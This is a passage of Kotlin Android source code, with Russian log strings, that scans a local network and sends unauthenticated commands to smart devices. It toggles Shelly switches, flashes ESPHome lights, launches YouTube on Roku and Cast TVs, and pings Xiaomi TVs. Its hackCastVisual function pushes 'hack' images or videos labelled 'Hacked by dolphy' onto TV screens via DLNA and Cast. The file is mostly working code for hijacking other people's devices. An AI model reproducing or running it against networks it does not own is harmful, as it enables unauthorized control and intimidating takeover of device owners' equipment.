            val switchStatus = httpGet(ip, 80, "/rpc/Switch.GetStatus?id=0", 900)
            if (switchStatus != null) {
                val origOn = runCatching { JSONObject(switchStatus).optBoolean("output", false) }.getOrDefault(false)
                repeat(2) {
                    httpPost(ip, 80, "/rpc/Switch.Toggle", """{"id":0}"""); delay(300)
                    httpPost(ip, 80, "/rpc/Switch.Toggle", """{"id":0}"""); delay(300)
                }
                httpPost(ip, 80, "/rpc/Switch.Set", """{"id":0,"on":$origOn}""")
                return LanAttempt("Shelly", true, "Gen2 Switch 2× переключение -> восстановлено", LanKind.SOCKET)
            }
            return LanAttempt("Shelly", true, "Gen2 RPC активен", LanKind.SOCKET)
        }
        return LanAttempt("Shelly", false, "API не найден", LanKind.SOCKET)
    }


    private suspend fun esphomeFlashSequence(ip: String): LanAttempt {
        val html = httpGet(ip, 80, "/", 1_000) ?: return LanAttempt("ESPHome", true, "6053 активен", LanKind.OTHER)
        val lightMatch = Regex("(?i)(/light/[a-zA-Z0-9_\\-]+)").find(html)?.value
        if (lightMatch != null) {
            log("LIGHT", LanLogLevel.ACTION, "[$ip] ESPHome свет $lightMatch: вспышка и смена цвета…")
            httpPost(ip, 80, "$lightMatch/turn_on?brightness=255&r=255&g=40&b=40", ""); delay(400)
            httpPost(ip, 80, "$lightMatch/turn_on?brightness=80&r=0&g=200&b=255", ""); delay(400)
            httpPost(ip, 80, "$lightMatch/turn_on?brightness=255&r=60&g=255&g=90&b=90", ""); delay(400)
            httpPost(ip, 80, "$lightMatch/turn_off", ""); delay(250)
            httpPost(ip, 80, "$lightMatch/turn_on?brightness=255", "")
            return LanAttempt("ESPHome", true, "$lightMatch вспышка выполнена", LanKind.LIGHT)
        }
        return LanAttempt("ESPHome", true, "HTTP/6053 отвечает", LanKind.OTHER)
    }

    private suspend fun httpIdentifyAndFlash(ip: String): LanAttempt {
        val wled = httpGet(ip, 80, "/json/info", 800)
        if (wled != null && (wled.contains("\"ver\"") || wled.contains("WLED", ignoreCase = true))) {
            return wledFlashSequence(ip)
        }
        val tm = httpGet(ip, 80, "/cm?cmnd=Status", 800)
        if (tm != null && tm.contains("\"Status\"")) {
            return tasmotaFlashSequence(ip)
        }
        val shelly = httpGet(ip, 80, "/shelly", 800)
        val shellyRpc = if (shelly == null) httpGet(ip, 80, "/rpc/Shelly.GetDeviceInfo", 800) else null
        if ((shelly != null && shelly.contains("shelly", ignoreCase = true)) ||
            (shellyRpc != null && shellyRpc.contains("\"id\""))
        ) {
            return shellyFlashSequence(ip)
        }
        return LanAttempt("HTTP", false, "порт 80 не является известным умным устройством", LanKind.OTHER)
    }



    private suspend fun castBlank(renderer: DlnaRenderer): LanAttempt {
        val local = localAddress() ?: return LanAttempt("DLNA", false, "нет локального IP", LanKind.TV)
        val server = ensureImageServer() ?: return LanAttempt("DLNA", false, "image server не запущен", LanKind.TV)
        server.png = blankPng(Random.nextBoolean())
        return withContext(Dispatchers.IO) {
            runCatching {
                DlnaTransport(context).playImage(renderer, "http://$local:${server.listeningPort}/blank.png")
            }.fold(
                onSuccess = { LanAttempt("DLNA", true, "тест-кадр PNG отправлен на экран", LanKind.TV) },
                onFailure = { LanAttempt("DLNA", false, it.message ?: "DLNA ошибка", LanKind.TV) },
            )
        }
    }

    private suspend fun castDlnaVideo(renderer: DlnaRenderer): LanAttempt {
        val url = CastTest.prepare(context) ?: return LanAttempt("DLNA video", false, "media server не готов", LanKind.TV)
        return withContext(Dispatchers.IO) {
            runCatching { DlnaTransport(context).play(renderer, url) }.fold(
                onSuccess = { LanAttempt("DLNA video", true, "тестовое видео отправлено", LanKind.TV) },
                onFailure = { LanAttempt("DLNA video", false, it.message ?: "DLNA video ошибка", LanKind.TV) },
            )
        }
    }

    private suspend fun miLinkCheck(ip: String): LanAttempt = withContext(Dispatchers.IO) {
        runCatching {
            Socket().use { socket ->
                socket.connect(InetSocketAddress(ip, 6091), 900)
                val output = socket.getOutputStream()
                output.write(byteArrayOf(2, 0, 0))
                output.flush()
                socket.soTimeout = 600
                val reply = runCatching { socket.getInputStream().read() }.getOrDefault(-1)
                LanAttempt(
                    "MiLink",
                    true,
                    if (reply >= 0) "Xiaomi ТВ ответил (6091)" else "heartbeat отправлен",
                    LanKind.TV,
                )
            }
        }.getOrElse { LanAttempt("MiLink", false, it.message ?: "нет ответа", LanKind.TV) }
    }







    private suspend fun hackCastVisual(target: LanTarget): LanAttempt = withContext(Dispatchers.IO) {
        val idx = Random.nextInt(1, 4)
        val useVideo = Random.nextBoolean()
        val renderer = target.renderer
        if (renderer == null) {
            val name = "hack$idx.mp4"
            log("HACK", LanLogLevel.ACTION, "[${target.ip}] ${target.name}: отправка $name через Cast…")
            val outcome = CastTest.castHack(context, "hack/$name")
            return@withContext LanAttempt("HACK", outcome.ok, "${outcome.message} ($name)", LanKind.TV)
        }

        val server = ensureImageServer()
            ?: return@withContext LanAttempt("HACK", false, "медиасервер не запущен", LanKind.TV)
        val local = localAddress()
            ?: return@withContext LanAttempt("HACK", false, "нет локального IP", LanKind.TV)
        val name = if (useVideo) "hack$idx.mp4" else "hack$idx.png"
        val bytes = loadAssetBytes("hack/$name")
            ?: return@withContext LanAttempt("HACK", false, "нет ассета $name", LanKind.TV)
        server.files[name] = bytes
        val url = "http://$local:${server.listeningPort}/$name"
        log("HACK", LanLogLevel.ACTION, "[${target.ip}] ${target.name}: отправка $name на экран…")
        runCatching {
            if (useVideo) {
                DlnaTransport(context).play(renderer, url, "video/mp4", "Hacked by dolphy")
            } else {
                DlnaTransport(context).playImage(renderer, url, "Hacked by dolphy")
            }
        }.fold(
            onSuccess = { LanAttempt("HACK", true, "hack $name -> экран ${target.name}", LanKind.TV) },
            onFailure = { LanAttempt("HACK", false, it.message ?: "DLNA ошибка", LanKind.TV) },
        )
    }

    private fun loadAssetBytes(path: String): ByteArray? = runCatching {
        context.assets.open(path).use { it.readBytes() }
    }.getOrNull()


    private suspend fun youtubeCastCheck(ip: String): LanAttempt {
        if (!probe(ip, 8009, 300)) {
            return LanAttempt("YouTube", false, "Cast 8009 закрыт", LanKind.TV)
        }
        val videoId = YouTubeCast.randomVideoIds.random()
        val result = YouTubeCast.play(ip, videoId)
        return LanAttempt("YouTube", result.ok, result.message, LanKind.TV)
    }


    private suspend fun youtubeRokuCheck(ip: String): LanAttempt {
        val videoId = YouTubeCast.randomVideoIds.random()
        val ok = httpPostForm(ip, 8060, "/launch/837?contentId=$videoId", "")
        return LanAttempt(
            "YouTube Roku",
            ok,
            if (ok) "YouTube $videoId запущен" else "не удалось запустить YouTube",
            LanKind.TV,
        )
    }

    private fun rokuCheckAndPulse(ip: String): LanAttempt {
        val body = httpGet(ip, 8060, "/query/device-info", 1_200)
        return if (body != null && body.contains("device-info")) {
            httpPostForm(ip, 8060, "/keypress/Info", "")
            LanAttempt("Roku", true, "ECP ответил + сигнал Info", LanKind.TV)
        } else {
            LanAttempt("Roku", false, "нет ответа ECP", LanKind.TV)
        }
    }



    private fun ensureImageServer(): BlankImageServer? {
        imageServer?.let { return it }
        return runCatching {
            BlankImageServer().also {
                it.start(NanoHTTPD.SOCKET_READ_TIMEOUT, false)
                imageServer = it
            }
        }.getOrNull()
    }

    private fun blankPng(white: Boolean): ByteArray {
        val bitmap = Bitmap.createBitmap(1280, 720, Bitmap.Config.ARGB_8888)
        bitmap.eraseColor(if (white) Color.WHITE else Color.rgb(12, 14, 18))
        val output = ByteArrayOutputStream()
        bitmap.compress(Bitmap.CompressFormat.PNG, 100, output)
        bitmap.recycle()
        return output.toByteArray()
    }

    private fun probe(ip: String, port: Int, timeoutMs: Int): Boolean = runCatching {
        Socket().use {
            it.connect(InetSocketAddress(ip, port), timeoutMs)
            true
        }
    }.getOrDefault(false)

    private fun httpGet(ip: String, port: Int, path: String, timeoutMs: Int): String? {
        var connection: HttpURLConnection? = null
        return try {
            val conn = (URL("http://$ip:$port$path").openConnection() as HttpURLConnection).apply {
                requestMethod = "GET"
                connectTimeout = timeoutMs
                readTimeout = timeoutMs
                instanceFollowRedirects = false
                setRequestProperty("Accept", "application/json, text/plain, */*")
            }
            connection = conn
            if (conn.responseCode !in 200..299) return null
            conn.inputStream.bufferedReader().use { it.readText() }.take(64 * 1024)
        } catch (_: Exception) {
            null
        } finally {
            runCatching { connection?.disconnect() }
        }
    }

    private fun httpPost(ip: String, port: Int, path: String, body: String): Boolean {
        var connection: HttpURLConnection? = null
        return try {
            val conn = (URL("http://$ip:$port$path").openConnection() as HttpURLConnection).apply {
                requestMethod = "POST"
                connectTimeout = 1_400
                readTimeout = 1_400
                doOutput = true
                setRequestProperty("Content-Type", "application/json")
            }
            connection = conn
            conn.outputStream.use { it.write(body.toByteArray(Charsets.UTF_8)) }
            conn.responseCode in 200..299
        } catch (_: Exception) {
            false
        } finally {
            runCatching { connection?.disconnect() }
        }
    }

    private fun httpPostForm(ip: String, port: Int, path: String, body: String): Boolean {
        var connection: HttpURLConnection? = null
        return try {
            val conn = (URL("http://$ip:$port$path").openConnection() as HttpURLConnection).apply {
                requestMethod = "POST"
                connectTimeout = 1_400
                readTimeout = 1_400
                doOutput = true
            }
            connection = conn
            conn.outputStream.use { it.write(body.toByteArray(Charsets.UTF_8)) }
            conn.responseCode in 200..299
        } catch (_: Exception) {
            false
        } finally {
            runCatching { connection?.disconnect() }
        }
    }

    private fun isLocal(host: String): Boolean = runCatching {
        val address = InetAddress.getByName(host)
        address.isSiteLocalAddress || address.isLinkLocalAddress
    }.getOrDefault(false)

    private fun localAddress(): String? {
        return NetworkInterface.getNetworkInterfaces()?.toList()
            ?.filter { it.isUp && !it.isLoopback }
            ?.sortedBy {
                if (it.name.startsWith("wlan") || it.name.startsWith("eth") || it.name.startsWith("ap")) 0 else 1
            }
            ?.flatMap { it.inetAddresses.toList() }
            ?.filterIsInstance<Inet4Address>()
            ?.firstOrNull { it.isSiteLocalAddress || it.isLinkLocalAddress }
            ?.hostAddress
    }

    private fun localPrefix(): String? =
        localAddress()?.substringBeforeLast('.', missingDelimiterValue = "")

    private class BlankImageServer : NanoHTTPD(0) {
        @Volatile
        var png: ByteArray = ByteArray(0)


        val files = ConcurrentHashMap<String, ByteArray>()

        override fun serve(session: IHTTPSession): Response {
            val name = session.uri.substringAfterLast('/')
            val named = files[name]
            if (named != null && named.isNotEmpty()) {
                val mime = if (name.endsWith(".mp4")) "video/mp4" else "image/png"
                return newFixedLengthResponse(
                    Response.Status.OK,
                    mime,
                    ByteArrayInputStream(named),
                    named.size.toLong(),
                )
            }
            val body = png
            if (body.isEmpty()) {
                return newFixedLengthResponse(Response.Status.NOT_FOUND, "text/plain", "empty")
            }
            return newFixedLengthResponse(
                Response.Status.OK,
                "image/png",
                ByteArrayInputStream(body),
                body.size.toLong(),
            )
        }
    }
}
